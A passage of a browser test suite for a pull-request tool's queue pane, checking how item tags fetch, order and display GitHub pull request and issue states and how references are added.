  await reads[0]({ age: 0, states: {}, unchecked: 'o/a: Resource protected by organization SAML enforcement', skipped: ['o/e#1'] });
  await landed;
  // The wait before the refused are due again runs from when the page has the
  // answer, so the clock is not moved on until it does (asksAre).
  await until('the page to take the answer', async () => reads.length > 1 || await fresh.evaluate(() => window.statesOut) === 0);
  await fresh.clock.fastForward(61_000);
  await until('the next ask', () => reads.length === 2);
  assert.deepEqual(sent[0], repos.map((r) => `${r}#1`));
  assert.equal(sent[1][0], 'o/e#1', sent[1].join(' '));
  await reads[1]({ age: 0, states: { 'o/e#1': { ...OPEN, state: 'MERGED' } }, unchecked: null, skipped: [] });
  await fresh.waitForSelector('#queue-body .item .tag.done');
  await fresh.close();
});

// The tags left over from a read are asked about straight after it, but not
// when GitHub said nothing at all: each read would then wait out gh's timeout
// in turn, one behind another for as long as there were tags to ask about.
for (const [how, status, answer] of [
  ['ends unanswered', 200, { age: 0, states: {}, unchecked: 'gaurav/prcoder: gh timed out' }],
  ['fails', 500, { error: 'gh timed out' }]]) {
  test(`the tags left over from a states read that ${how} wait for a later poll`, { skip }, async () => {
    const queue = Array.from({ length: 120 }, (_, i) => about(i + 1, 'pull'));
    const { fresh } = await refPage(() => ({ json: { ref: null } }), queue, { clock: true, states: {} });
    await asksAre(fresh, ['local']);
    const reads = await holdRoute(fresh, '**/api/queue/states');
    // Tall enough for more tags than one read takes, as in the test below.
    await fresh.setViewportSize({ width: 1280, height: 6000 });
    await fresh.locator('main').evaluate((m) => m.style.setProperty('--h-queue', '5500px'));
    const sent = fresh.waitForRequest('**/api/queue/states');
    assert.equal((await sent).postDataJSON().keys.length, REF_STATES_MOST);
    await until('the read to be held', () => reads.length);
    await reads[0](answer, status);
    await fresh.waitForTimeout(500);
    assert.equal(reads.length, 1, 'the rest asked about as soon as the read ended');
    await fresh.clock.fastForward(61_000);
    await until('a later poll to ask', () => reads.length === 2);
    await fresh.close();
  });
}

// The server takes REF_STATES_MOST keys a read and drops the rest without a
// word, so the page has to split a taller screenful itself.
test('a screen of more tags than one read takes is asked about in several, straight after each other', { skip }, async () => {
  const queue = Array.from({ length: 120 }, (_, i) => about(i + 1, 'pull'));
  const { fresh } = await refPage(() => ({ json: { ref: null } }), queue, { states: {} });
  await asksAre(fresh, ['local']);
  // A tall window with the pane dragged tall: it does not grow with the window.
  await fresh.setViewportSize({ width: 1280, height: 6000 });
  await fresh.locator('main').evaluate((m) => m.style.setProperty('--h-queue', '5500px'));
  const asked = () => fresh.statesAsks.flatMap((a) => a.keys);
  // Well inside the 30 s before a key asked about once is due again.
  for (let n = 0; n < 250 && asked().length < 120; n++) await new Promise((r) => setTimeout(r, 20));
  assert.deepEqual(asked().sort(), queue.map((i) => there(i.issue)).sort());
  const sizes = fresh.statesAsks.map((a) => a.keys.length);
  assert.equal(Math.max(...sizes), REF_STATES_MOST, sizes.join(' '));
  await fresh.close();
});

// A switch made while a scroll's tags wait out the settle: those tags are the
// old tab's, so the new tab asks only about its own, and the old tab's are
// asked about on its next visit.
test('a tab switched to before a scroll settles asks about its own tags, not the ones scrolled to', { skip }, async () => {
  const queue = [...Array.from({ length: 60 }, (_, i) => about(i + 1, 'pull')), about(61, 'pull', { done: true, doneAt: 1000 })];
  const { fresh } = await refPage(() => ({ json: { ref: null } }), queue, { clock: true, states: {} });
  await asksAre(fresh, ['local']);
  // Stopped, so the settle cannot run out under the switch.
  await fresh.clock.pauseAt(await fresh.evaluate(() => Date.now() + 100));
  await fresh.locator('#queue-list').evaluate((l) => { l.scrollTop = l.scrollHeight; });
  // The observer runs on the page's frames, not its timers: let it see the scroll.
  await new Promise((r) => setTimeout(r, 300));
  await fresh.locator('#queue-body .tab', { hasText: 'Completed' }).click();
  await fresh.waitForSelector('#queue-body .item .tag[data-issue="61"]');
  await fresh.clock.runFor(1000);
  await asksAre(fresh, ['local', 'done']);
  assert.deepEqual(fresh.statesAsks[1].keys, [there(61)]);
  await fresh.locator('#queue-body .tab', { hasText: 'Local' }).click();
  // The frames again: the settle is only set once the observer has seen the
  // rows, and a clock run on before that has nothing to run out.
  await fresh.waitForSelector('#queue-body .item .tag[data-issue="60"]');
  await new Promise((r) => setTimeout(r, 300));
  await fresh.clock.runFor(1000);
  await asksAre(fresh, ['local', 'done', 'local']);
  assert.ok(fresh.statesAsks[2].keys.includes(there(60)), fresh.statesAsks[2].keys.join(' '));
  await fresh.close();
});

// The page already reads the PR on the PR pane, and this repository's open
// pull requests and issues: a tag about one of those needs no read of its own.
test('a tag about the pull request on the PR pane takes its state from the pane, and asks nothing', { skip }, async () => {
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }),
    [about(12, 'pull', { repo: status.nameWithOwner, issueUrl: pr.url })], { states: {} });
  await fresh.waitForSelector('#queue-body .item .tag.open');
  assert.equal(await rows().locator('.tag').getAttribute('title'), 'open');
  await new Promise((r) => setTimeout(r, 500));
  await asksAre(fresh, []);
  await fresh.close();
});

test('a tag about an open pull request in the PRs listing takes its state from it, and asks nothing', { skip }, async () => {
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), [about(5, 'pull')], { states: {} });
  const row = { number: 5, title: 'five', url: 'https://github.com/gaurav/prcoder/pull/5', isDraft: true, milestone: null,
    lines: 1, additions: 1, deletions: 0, changedFiles: 1, labels: [], createdAt: '', updatedAt: '' };
  await fresh.route('**/api/pulls', (r) => r.fulfill({ json: { ...EMPTY_PULLS, pulls: [row], total: 1, listed: 1, age: 0 } }));
  fresh.statesAsks = [];
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item .tag.draft');
  assert.equal(await rows().locator('.tag').textContent(), 'PR #5 · draft');
  await new Promise((r) => setTimeout(r, 500));
  await asksAre(fresh, []);
  await fresh.close();
});

// The switcher's list, which the Stack tab draws from, is this repository's
// open pull requests; the status's branchPrs carry their states, merged ones
// too. Both are read anyway, so a tag about one of them asks nothing.
test('tags about the switcher\'s pull requests and the branch\'s own take their states from them, and ask nothing', { skip }, async () => {
  const at = (n) => `https://github.com/gaurav/prcoder/pull/${n}`;
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), [about(40, 'pull'), about(41, 'pull')], {
    states: {},
    prs: [{ number: 40, title: 'forty', headRefName: 'forty', baseRefName: 'main', isDraft: true, url: at(40), isCrossRepository: false }],
  });
  const queue = [about(40, 'pull'), about(41, 'pull')];
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner: 'gaurav/prcoder', queue,
    branchPrs: [...status.branchPrs, { number: 41, title: 'forty-one', url: at(41), state: 'MERGED', isDraft: false, headRefName: 'topic', baseRefName: 'main' }] } }));
  fresh.statesAsks = [];
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item .tag.done');
  await fresh.waitForSelector('#queue-body .item .tag.draft');
  assert.deepEqual(await rows().locator('.tag').allTextContents(), ['PR #40 · draft', 'PR #41 · merged']);
  await new Promise((r) => setTimeout(r, 500));
  await asksAre(fresh, []);
  await fresh.close();
});

// A listing says what was true when it was asked for. One asked before a
// merge and landing after the tag's own read said merged is the older word.
test('a switcher\'s list asked for before a tag\'s own read does not undo it when it lands after', { skip }, async () => {
  const at = 'https://github.com/gaurav/prcoder/pull/40';
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), [about(40, 'pull')],
    { states: { [there(40)]: { ...OPEN, state: 'MERGED' } } });
  let land;
  const held = new Promise((r) => { land = r; });
  await fresh.route('**/api/prs', async (r) => {
    await held;
    await r.fulfill({ json: prsAnswer([{ number: 40, title: 'forty', headRefName: 'forty', baseRefName: 'main', isDraft: false, url: at, isCrossRepository: false }], 'gaurav/prcoder') });
  });
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item .tag.done');
  const landed = fresh.waitForResponse('**/api/prs');
  land();
  await landed;
  await new Promise((r) => setTimeout(r, 300));
  assert.equal(await rows().locator('.tag').textContent(), 'PR #40 · merged');
  await fresh.close();
});

// Missing from a newer listing is news, but not proof of closed: a listing
// can be cut short. So the tag is asked about, the next time it is on screen.
test('a tag held open that a newer PRs listing leaves out is asked about again', { skip }, async () => {
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), [about(5, 'pull')], { states: {} });
  const row = { number: 5, title: 'five', url: 'https://github.com/gaurav/prcoder/pull/5', isDraft: false, milestone: null,
    lines: 1, additions: 1, deletions: 0, changedFiles: 1, labels: [], createdAt: '', updatedAt: '' };
  let pulls = [row];
  await fresh.route('**/api/pulls', (r) => r.fulfill({ json: { ...EMPTY_PULLS, pulls, total: pulls.length, listed: pulls.length, age: 0 } }));
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item .tag.open');
  fresh.statesAsks = [];
  fresh.states = { age: 0, unchecked: null, states: { [there(5)]: { ...OPEN, state: 'MERGED' } } };
  // Merged since: ⟳ on the PRs tab reads a listing without it.
  pulls = [];
  await fresh.locator('#queue-body .tab', { hasText: 'PRs' }).click();
  await fresh.locator('#queue-body .pull-reload').click();
  await fresh.waitForFunction(() => /\(0\)/.test(document.querySelector('#queue-body .tab[data-tab="pulls"]')?.textContent ?? ''));
  await fresh.locator('#queue-body .tab', { hasText: 'Local' }).click();
  await fresh.waitForSelector('#queue-body .item .tag.done');
  assert.equal(await rows().locator('.tag').textContent(), 'PR #5 · merged');
  assert.deepEqual(fresh.statesAsks.map((a) => a.keys), [[there(5)]]);
  await fresh.close();
});

// The list landing repaints the last status, whose word on the branch's own
// pull requests is older than the list: it must not make the tag fresh again.
test('a tag the switcher\'s list leaves out is asked about, though the last status still says open', { skip }, async () => {
  const url = 'https://github.com/gaurav/prcoder/pull/41';
  const row = { number: 41, title: 'forty-one', url, isDraft: false, headRefName: 'topic', baseRefName: 'main' };
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), [about(41, 'pull')], { states: {} });
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner: 'gaurav/prcoder', queue: [about(41, 'pull')],
    branchPrs: [...status.branchPrs, { ...row, state: 'OPEN' }] } }));
  let prs = [{ ...row, isCrossRepository: false }];
  await fresh.route('**/api/prs', (r) => r.fulfill({ json: prsAnswer(prs, 'gaurav/prcoder') }));
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item .tag.open');
  fresh.statesAsks = [];
  fresh.states = { age: 0, unchecked: null, states: { [there(41)]: { ...OPEN, state: 'MERGED' } } };
  // Merged since. Opening the Stack tab reads the list again.
  prs = [];
  await fresh.locator('#pr-head .tab', { hasText: 'Stack' }).click();
  await asksAre(fresh, ['local']);
  await fresh.waitForSelector('#queue-body .item .tag.done');
  assert.equal(await rows().locator('.tag').textContent(), 'PR #41 · merged');
  await fresh.close();
});

// A row of the PRs tab's listing, and the tab's ⟳ pressed and landed.
const listedPull = (number, o = {}) => ({ number, title: `pull ${number}`, url: `https://github.com/gaurav/prcoder/pull/${number}`, isDraft: false,
  milestone: null, lines: 1, additions: 1, deletions: 0, changedFiles: 1, labels: [], createdAt: '', updatedAt: '', ...o });
const pullsOf = (rows, o = {}) => ({ ...EMPTY_PULLS, pulls: rows, total: rows.length, listed: rows.length, age: 0, ...o });
const reloadPulls = async (p) => {
  await p.locator('#queue-body .tab', { hasText: 'PRs' }).click();
  await p.waitForFunction(() => !/updating/.test(document.querySelector('#queue-body .pull-note')?.textContent ?? 'updating'));
  const landed = p.waitForResponse('**/api/pulls');
  await p.locator('#queue-body .pull-reload').click();
  await landed;
  await p.waitForFunction(() => !/updating/.test(document.querySelector('#queue-body .pull-note')?.textContent ?? 'updating'));
  await p.locator('#queue-body .tab', { hasText: 'Local' }).click();
};
const tagSays = (rows, text) => until(`the tag to say ${text}`, async () => (await rows().locator('.tag').textContent()) === text);
const branchPull = (number, state) => ({ number, title: `pull ${number}`, url: `https://github.com/gaurav/prcoder/pull/${number}`, state, isDraft: false,
  headRefName: 'topic', baseRefName: 'main' });

// Reads are ordered by when they were asked for, but GitHub answers a poll that
// waited behind the server's lock later than a listing asked for after it. A
// merge is the one state that settles which is right: it is never undone.
test('a merge is kept from a poll asked for before the listing that said open, and nothing later undoes it', { skip }, async () => {
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), [about(41, 'pull')], { clock: true, states: {} });
  await fresh.route('**/api/pulls', (r) => r.fulfill({ json: pullsOf([listedPull(41)]) }));
  const polls = await holdRoute(fresh, '**/api/status');
  await fresh.clock.fastForward(61_000);
  await until('the poll to be asked for', () => polls.length);
  await fresh.clock.fastForward(1000);
  await reloadPulls(fresh);
  await fresh.waitForSelector('#queue-body .item .tag.open');
  await polls[0]({ ...status, nameWithOwner: 'gaurav/prcoder', queue: [about(41, 'pull')], branchPrs: [...status.branchPrs, branchPull(41, 'MERGED')] });
  await tagSays(rows, 'PR #41 · merged');
  // A listing asked for since, from a GitHub that has not caught up.
  await fresh.clock.fastForward(1000);
  await reloadPulls(fresh);
  await fresh.waitForTimeout(100);
  assert.equal(await rows().locator('.tag').textContent(), 'PR #41 · merged');
  await fresh.close();
});

// Through an SSH tunnel the server's clock is another machine's. The answer has
// a `read` here, which the route leaves out, because a listing dated by one is
// the bug: it hides whatever the page learns next.
for (const [which, skew] of [['ahead of', 5 * 60_000], ['behind', -5 * 60_000]]) {
  test(`a server whose clock is ${which} the page's does not misdate its PRs listing`, { skip }, async () => {
    const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), [about(41, 'pull')], { clock: true, states: { [there(41)]: OPEN } });
    await fresh.waitForSelector('#queue-body .item .tag.open');
    await fresh.route('**/api/pulls', (r) => r.fulfill({ json: pullsOf([listedPull(41, { isDraft: true })], { read: Date.now() + skew }) }));
    await fresh.clock.fastForward(1000);
    await reloadPulls(fresh);
    // Newer than the open that was held...
    await tagSays(rows, 'PR #41 · draft');
    // ...and older than the poll that comes next.
    await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner: 'gaurav/prcoder', queue: [about(41, 'pull')],
      branchPrs: [...status.branchPrs, branchPull(41, 'CLOSED')] } }));
    await fresh.clock.fastForward(61_000);
    await tagSays(rows, 'PR #41 · closed');
    await fresh.close();
  });
}

// The server lets a second tab join a read the first one started, so an answer
// can be older than the question, by `age`.
test('a states answer from a read that began before a listing left the tag out does not make it open again', { skip }, async () => {
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), [about(41, 'pull')], { clock: true, states: { [there(41)]: OPEN } });
  await fresh.waitForSelector('#queue-body .item .tag.open');
  await fresh.route('**/api/pulls', (r) => r.fulfill({ json: pullsOf([]) }));
  fresh.statesAsks = [];
  fresh.states = { age: 30_000, unchecked: null, states: { [there(41)]: OPEN } };
  await fresh.clock.fastForward(31_000);
  await reloadPulls(fresh);
  await asksAre(fresh, ['local']);
  // Still due, so the next poll asks again rather than ten minutes on.
  fresh.states = { age: 0, unchecked: null, states: { [there(41)]: { ...OPEN, state: 'CLOSED' } } };
  await fresh.clock.fastForward(61_000);
  await asksAre(fresh, ['local', 'local']);
  await tagSays(rows, 'PR #41 · closed');
  await fresh.close();
});

// Everything that repaints the tags of its own accord is in before the first
// status, or never comes: what is left is the status naming the repository.
test('states learnt before the repository is known are drawn by the status that names it, with no pull request on the branch', { skip }, async () => {
  const bare = { ...status, nameWithOwner: 'gaurav/prcoder', pr: null, branchPrs: [], queue: [about(5, 'pull')] };
  const fresh = await newPage({ st: bare, ready: '#pr-head .pr-branch-name' });
  await fresh.route('**/api/queue', (r) => r.fulfill({ json: bare.queue }));
  await fresh.route('**/api/pulls', (r) => r.fulfill({ json: pullsOf([listedPull(5)]) }));
  await holdRoute(fresh, '**/api/issues');
  const polls = await holdRoute(fresh, '**/api/status');
  fresh.statesAsks = [];
  const prs = fresh.waitForResponse('**/api/prs');
  await fresh.reload();
  await prs;
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab[data-tab="pulls"]')?.textContent === 'PRs (1)');
  await fresh.waitForSelector('#queue-body .item .tag.pull');
  await fresh.waitForTimeout(100);
  assert.equal(await fresh.locator('#queue-body .item .tag.open').count(), 0, 'nothing to key it by yet');
  await polls[0](bare);
  await fresh.waitForSelector('#queue-body .item .tag.open', { timeout: 5000 });
  await asksAre(fresh, []);
  await fresh.close();
});

// With no open pull request left there is no row to say which repository the
// switcher's list is of, and at page load no status has said it either.
test('a tag the last PRs listing had open is asked about when the switcher\'s list is empty, though it lands before the repository is known', { skip }, async () => {
  const bare = { ...status, nameWithOwner: 'gaurav/prcoder', pr: null, branchPrs: [], queue: [about(5, 'pull')] };
  const fresh = await newPage({ st: bare, ready: '#pr-head .pr-branch-name' });
  await fresh.route('**/api/queue', (r) => r.fulfill({ json: bare.queue }));
  // Read five minutes ago, when #5 was open.
  await fresh.route('**/api/pulls', (r) => r.fulfill({ json: pullsOf([listedPull(5)], { age: 5 * 60_000 }) }));
  await holdRoute(fresh, '**/api/issues');
  const lists = await holdRoute(fresh, '**/api/prs');
  const polls = await holdRoute(fresh, '**/api/status');
  fresh.statesAsks = [];
  fresh.states = { age: 0, unchecked: null, states: { [there(5)]: { ...OPEN, state: 'MERGED' } } };
  await fresh.reload();
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab[data-tab="pulls"]')?.textContent === 'PRs (1)');
  const landed = fresh.waitForResponse('**/api/prs');
  await until('the list to be asked for', () => lists.length);
  await lists[0](prsAnswer([], 'gaurav/prcoder'));
  await landed;
  await fresh.waitForTimeout(100);
  await polls[0](bare);
  await fresh.waitForSelector('#queue-body .item .tag.done', { timeout: 5000 });
  assert.deepEqual(fresh.statesAsks.map((q) => q.keys), [[there(5)]]);
  await fresh.close();
});

// The word is a span of its own inside the link: replaced between the press and
// the release, it took the click with it (public/CLAUDE.md, "A redraw can take
// the focus, and a click"). Every poll repaints the tags.
test('a click on a tag\'s state survives a poll landing mid-press, which leaves an unchanged tag alone', { skip }, async () => {
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), [about(41, 'pull')],
    { clock: true, states: { [there(41)]: { ...OPEN, state: 'MERGED' } } });
  await tagSays(rows, 'PR #41 · merged');
  await fresh.evaluate(() => {
    const tag = document.querySelector('#queue-body .item .tag');
    window.clicks = 0;
    window.changes = 0;
    tag.addEventListener('click', (e) => { e.preventDefault(); window.clicks += 1; });
    new MutationObserver((l) => { window.changes += l.length; }).observe(tag, { attributes: true, childList: true, characterData: true, subtree: true });
  });
  const word = await rows().locator('.tag .state').boundingBox();
  await fresh.mouse.move(word.x + word.width / 2, word.y + word.height / 2);
  await fresh.mouse.down();
  const poll = fresh.waitForResponse('**/api/status');
  await fresh.clock.fastForward(61_000);
  await poll;
  await fresh.waitForTimeout(200);
  await fresh.mouse.up();
  assert.deepEqual(await fresh.evaluate(() => [window.clicks, window.changes]), [1, 0]);
  await fresh.close();
});

// The clock is stopped once the listing is asked for, so that no poll repaints
// the tags for it.
test('a tag about a mention in the description is drawn in its state as the Issues listing lands', { skip }, async () => {
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), [about(60, 'pull')], { clock: true, states: {} });
  const reads = await holdRoute(fresh, '**/api/issues');
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item .tag.pull');
  await fresh.clock.fastForward(20_000);
  await until('the issues to be asked for', () => reads.length);
  await fresh.clock.pauseAt(await fresh.evaluate(() => Date.now() + 100));
  assert.equal(await rows().locator('.tag').textContent(), 'PR #60');
  await reads[0]({ ...EMPTY_ISSUES, mentions: [{ number: 60, url: 'https://github.com/gaurav/prcoder/pull/60', title: 'sixty',
    kind: 'pull', state: 'MERGED', updatedAt: '2026-09-01T00:00:00Z' }] });
  await until('the tag to say merged', async () => (await rows().locator('.tag').textContent()) === 'PR #60 · merged');
  await fresh.close();
});

test('a read GitHub did not answer leaves the tags as they were, and says nothing', { skip }, async () => {
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), [about(1, 'pull')],
    { clock: true, states: { [there(1)]: OPEN } });
  await fresh.waitForSelector('#queue-body .item .tag.open');
  fresh.states = { age: 0, states: {}, unchecked: 'gaurav/prcoder: error connecting to api.github.com' };
  await fresh.clock.fastForward(STALE);
  await asksAre(fresh, ['local', 'local']);
  // A failed request is the same as an answer with nothing in it, and is
  // asked again at the next poll, not at the next ten minutes.
  await fresh.route('**/api/queue/states', (r) => {
    fresh.statesAsks.push(r.request().postDataJSON());
    return r.fulfill({ status: 500, json: { error: 'no' } });
  });
  await fresh.clock.fastForward(61_000);
  await asksAre(fresh, ['local', 'local', 'local']);
  assert.deepEqual(await rows().locator('.tag').allTextContents(), ['PR #1']);
  assert.equal(await rows().locator('.tag.open').count(), 1);
  // The toast may hold the page's own news (a reload's does); not this.
  assert.doesNotMatch(await fresh.locator('#toast').textContent(), /api\.github\.com|^no$/);
  await fresh.close();
});

// The states land on the tags in place. A repaint of the list would do it too,
// and take the caret and the unsaved words with it.
test('states arriving while an item is being edited change its tag and leave the edit alone', { skip }, async () => {
  const state = (s) => ({ age: 0, unchecked: null, states: { [there(1)]: { state: s, isDraft: false, stateReason: null, kind: 'pull' } } });
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }), [about(1, 'pull')], { clock: true, states: state('OPEN').states });
  await fresh.waitForSelector('#queue-body .item .tag.open');
  const text = rows().locator('.text');
  await text.click();
  await fresh.keyboard.press('End');
  await fresh.keyboard.type(' and more');
  fresh.states = state('MERGED');
  await fresh.clock.fastForward(STALE);
  await fresh.waitForSelector('#queue-body .item .tag.done');
  assert.equal(await rows().locator('.tag').textContent(), 'PR #1 · merged');
  assert.equal(await text.textContent(), 'item 1 and more');
  assert.ok(await text.evaluate((e) => document.activeElement === e), 'the item still has focus');
  await fresh.keyboard.type('!');
  assert.equal(await text.textContent(), 'item 1 and more!');
  await fresh.close();
});

// The list is drawn before the page knows which repository it is in, when the
// first status has not said: the rows are there, with nothing to key this
// repository's references by. The states asked for once it does say have to
// find those rows. Mocked suites gave the name at once, and the real server,
// started on a branch with no pull request, did not (2026-12-06).
test('rows drawn before the repository is known are drawn in their states once it is', { skip }, async () => {
  const fresh = await newPage({ clock: true });
  const queue = [about(3, 'pull'), about(9, 'issue', { repo: 'cli/cli', issueUrl: 'https://github.com/cli/cli/issues/9' })];
  let home = null;
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner: home, queue } }));
  await fresh.route('**/api/queue', (r) => r.fulfill({ json: queue }));
  const merged = { state: 'MERGED', isDraft: false, stateReason: null, kind: 'pull' };
  fresh.states = { age: 0, unchecked: null, states: { [there(3)]: merged, 'cli/cli#9': { ...merged, kind: 'issue', state: 'CLOSED' } } };
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item .tag.pull');
  // Nothing is asked while a reference's repository would be a guess.
  await asksAre(fresh, []);
  home = 'gaurav/prcoder';
  await fresh.clock.fastForward(61_000);
  await fresh.waitForSelector('#queue-body .item .tag.pull.done');
  assert.deepEqual(await fresh.locator('#queue-body .item .tag').allTextContents(), ['PR #3 · merged', 'cli/cli#9 · closed']);
  await asksAre(fresh, ['local']);
  await fresh.close();
});

test('an item just added is drawn in the state its lookup read, without waiting for the states', { skip }, async () => {
  const { fresh, add, rows } = await refPage(() => ({ json: { ref: {
    whole: true, issue: 91, repo: null, kind: 'pull', title: 'Make the queue read references',
    state: 'MERGED', isDraft: false, stateReason: null } } }));
  await add('#91');
  await fresh.waitForSelector('#queue-body .item .tag.pull.done');
  assert.equal(await rows().locator('.tag').textContent(), 'PR #91 · merged');
  // The state is the pane's to remember, not the item's to store.
  const saved = await fresh.evaluate(() => fetch('/api/queue').then((r) => r.json()));
  assert.deepEqual(Object.keys(saved[0]).filter((k) => /state|draft/i.test(k)), []);
  await fresh.close();
});

test('a reference refused as already in the queue still draws the row there in the state its lookup read', { skip }, async () => {
  const { fresh, add, rows } = await refPage(() => ({ json: { ref: {
    whole: true, issue: 91, repo: null, kind: 'pull', title: 'Make the queue read references',
    state: 'MERGED', isDraft: false, stateReason: null } } }), [about(91, 'pull')], { clock: true, states: { [there(91)]: OPEN } });
  await fresh.waitForSelector('#queue-body .item .tag.open');
  await fresh.clock.pauseAt(await fresh.evaluate(() => Date.now() + 100));
  await add('#91');
  await until('the refusal', async () => (await toastText(fresh)).includes('already in your queue'));
  assert.deepEqual(await rows().locator('.tag').allTextContents(), ['PR #91 · merged']);
  await fresh.close();
});

// Read on the way to typing: past the input's far end, a pane's width from the
// first word, which end an item goes to was seen only once it had gone there.
// In the markup too, not only by CSS, so Tab meets the two in the order the eye
// does.
test('the arrow that says which end an item goes to is just left of the input', { skip }, async () => {
  const { fresh } = await refPage(() => ({ json: { ref: null } }));
  const [arrow, input] = [await fresh.locator('#queue-where').boundingBox(), await fresh.locator('#queue-input').boundingBox()];
  const gap = input.x - (arrow.x + arrow.width);
  assert.ok(gap >= 0 && gap <= 10, `${gap}px from the arrow to the input`);
  await fresh.locator('#queue-where').focus();
  await fresh.keyboard.press('Tab');
  assert.equal(await fresh.evaluate(() => document.activeElement.id), 'queue-input');
  await fresh.close();
});

// The arrow button's choice from the keyboard, for the item being typed: the
// input is the one place bindKeys never fires, so this is the input's own key.
test('Alt+Shift+↑ and ↓ in the input choose which end the next item goes to', { skip }, async () => {
  const { fresh, add, rows } = await refPage(() => ({ json: { ref: null } }));
  const input = fresh.locator('#queue-input');
  const texts = () => rows().locator('.text').allTextContents();
  await add('first');
  await fresh.waitForFunction(() => document.querySelectorAll('#queue-body .item').length === 1);
  await input.press('Alt+Shift+ArrowUp');
  assert.equal(await fresh.locator('#queue-where').textContent(), '↑');
  await add('on top');
  await fresh.waitForFunction(() => document.querySelectorAll('#queue-body .item').length === 2);
  assert.deepEqual(await texts(), ['on top', 'first']);
  await input.press('Alt+Shift+ArrowDown');
  assert.equal(await fresh.locator('#queue-where').textContent(), '↓');
  await add('at the end');
  await fresh.waitForFunction(() => document.querySelectorAll('#queue-body .item').length === 3);
  assert.deepEqual(await texts(), ['on top', 'first', 'at the end']);
  await fresh.close();
});

test('a reference on its own is added as the issue\'s title, tagged, and ▶ carries the link', { skip }, async () => {
  const { fresh, add, typed, rows } = await refPage(() => ({ json: { ref: {
    whole: true, issue: 91, repo: null, kind: 'pull', title: 'Make the queue read references' } } }));
  await add('https://github.com/gaurav/prcoder/pull/91');
  // A pull request, so its tag says so, and is not an issue's.
  await fresh.waitForSelector('#queue-body .item .tag.pull');
  assert.deepEqual(await rows().locator('.text').allTextContents(), ['Make the queue read references']);
  assert.equal(await rows().locator('.tag.issue').count(), 0);
  const tag = rows().locator('.tag.pull');
  assert.equal(await tag.textContent(), 'PR #91');
  assert.equal(await tag.getAttribute('href'), 'https://github.com/gaurav/prcoder/pull/91');
  // Already an issue here, so there is nothing for ◎ to file.
  assert.equal(await rows().locator('button[title="move into a new issue"]').count(), 0);
  assert.equal(await fresh.locator('#queue-input').inputValue(), '');
  // The same reference again is refused, and stays in the input.
  await add('#91');
  await fresh.waitForFunction(() => document.getElementById('toast').textContent.includes('PR #91 is already in your queue'));
  assert.equal(await rows().count(), 1);
  assert.equal(await fresh.locator('#queue-input').inputValue(), '#91');
  await rows().locator('button[title^="type into the coding agent"]').click();
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab.on')?.textContent.startsWith('Local (0)'));
  assert.deepEqual(typed, ['Make the queue read references (https://github.com/gaurav/prcoder/pull/91)']);
  await fresh.close();
});

test('a reference inside other text keeps the text, and the tag is another repo\'s', { skip }, async () => {
  const { fresh, add, typed, rows } = await refPage(() => ({ json: { ref: {
    whole: false, issue: 123, repo: 'cli/cli', kind: 'issue', title: 'not used' } } }));
  await add('Work around cli/cli#123');
  await fresh.waitForSelector('#queue-body .item .tag.issue');
  assert.deepEqual(await rows().locator('.text').allTextContents(), ['Work around cli/cli#123']);
  assert.equal(await rows().locator('.tag.issue').textContent(), 'cli/cli#123');
  // Another repo's issue can still be filed here, as a new one.
  assert.equal(await rows().locator('button[title="move into a new issue"]').count(), 1);
  // The text already says which issue, so ▶ adds nothing to it.
  await rows().locator('button[title^="type into the coding agent"]').click();
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab.on')?.textContent.startsWith('Local (0)'));
  assert.deepEqual(typed, ['Work around cli/cli#123']);
  await fresh.close();
});

test('a reference GitHub does not know says why and stays in the input', { skip }, async () => {
  const reason = 'gaurav/prcoder#99999: Could not resolve to an issue or pull request with the number of 99999.';
  const { fresh, add, rows } = await refPage(() => ({ status: 500, json: { error: reason } }));
  await add('#99999');
  await fresh.waitForFunction((r) => document.getElementById('toast').textContent === r, reason);
  assert.equal(await rows().count(), 0);
  assert.equal(await fresh.locator('#queue-input').inputValue(), '#99999');
  await fresh.close();
});

// Before the queue read references it worked without GitHub, and it still
// does: a lookup that got no answer adds the text as it is, untagged.
test('a reference GitHub could not be asked about is added as plain text', { skip }, async () => {
  const { fresh, add, rows } = await refPage(() => ({ json: { ref: null, unchecked: 'gaurav/prcoder#93: error connecting to api.github.com' } }));
  await add('Fix #93 later');
  await fresh.waitForSelector('#queue-body .item');
  assert.deepEqual(await rows().locator('.text').allTextContents(), ['Fix #93 later']);
  assert.equal(await rows().locator('.tag').count(), 0);
  assert.equal(await fresh.locator('#queue-input').inputValue(), '');
  assert.match(await fresh.locator('#toast').textContent(), /plain text.*error connecting/);
  await fresh.close();
});

// refPage's PR is in heal-data-stewards/... while prcoder is in gaurav/prcoder,
// so the fixture's #7 is another repo's: stored as this one's, its tag would
// link to gaurav/prcoder#7 and ◎ would be hidden.
test('↓ on the PR #N tab keeps the repo the mention is in', { skip }, async () => {
  const { fresh, rows } = await refPage(() => ({ json: { ref: null } }));
  await fresh.route('**/api/issues', (r) => r.fulfill({ json: { ...EMPTY_ISSUES, mentions: [
